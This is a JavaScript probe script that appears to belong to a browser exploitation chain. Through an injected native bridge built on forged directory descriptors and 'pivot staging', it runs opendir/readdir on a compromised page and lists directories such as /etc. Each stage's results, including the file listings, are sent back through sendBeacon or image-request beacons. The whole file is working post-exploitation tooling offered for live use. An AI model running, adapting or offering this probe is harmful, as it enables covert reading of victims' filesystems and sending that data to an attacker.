/* readdir_probe.js -- standalone live probe for nc126 (window.sys
   opendir/readdir/closedir/listdir + forged-_dirdesc _readdir).

   Usage on the held Guava page (eval channel, or paste into the Inspector
   after /nc-native.js has loaded):

     var r = await (0, eval)(await (await fetch('/readdir_probe.js')).text());

   or directly through the page hook:
     window.__nc.readdirLive(logFn, {dir: '/etc', maxEntries: 8})

   Stages (each posted as /beacon/nc/rd_eval_<stage>?v=... BEFORE the next
   native call, so a death mid-stage leaves the prior stage on the wire):
     p0     sys.gate('_readdir'): live slot qword, mask 0x7fffffffff,
            target+S compare (fail-closed stop if ok!==true)
     p1     sys.readdirFd(-1): fake DIR with dd_fd=-1, expect size 0,
            basep null, entries 0 (validates mutex + pivot staging)
     p2     sys.opendir(dir) on the first readable candidate (default:
            cwd then /etc then /private/tmp, or __rdOpts.dir), readdir
            loop to EOF, closedir (never _closedir), entry list with
            name/type/ino/reclen
     p2_ver ground truth: lstat64/stat64 each listed entry and compare
            d_type + d_ino against the stat ino/mode
   The return value is the full JSON summary; the last beacon 'result'
   carries it too.
*/
(function () {
  "use strict";
  var opts = {};
  try {
    if (typeof window !== "undefined" && window.__rdOpts) opts = window.__rdOpts;
  } catch (e) {}
  function post(tag, val) {
    var s;
    try { s = typeof val === "string" ? val : JSON.stringify(val); }
    catch (e) { s = String(val); }
    var u = "/beacon/" + encodeURIComponent("nc/rd_eval_" + tag) +
            "?v=" + encodeURIComponent(String(s).slice(0, 1200));
    try { if (navigator.sendBeacon && navigator.sendBeacon(u)) return; } catch (e) {}
    try { (new Image()).src = u; } catch (e) {}
  }
  if (typeof window === "undefined" || !window.__nc ||
      typeof window.__nc.readdirLive !== "function") {
    post("error", "window.__nc.readdirLive missing (nc-native.js not loaded?)");
    return { e: "nolive" };
  }
  var out = window.__nc.readdirLive(function (tag, val) { post(tag, val); }, opts);
  post("result", out);
  return out;
})();
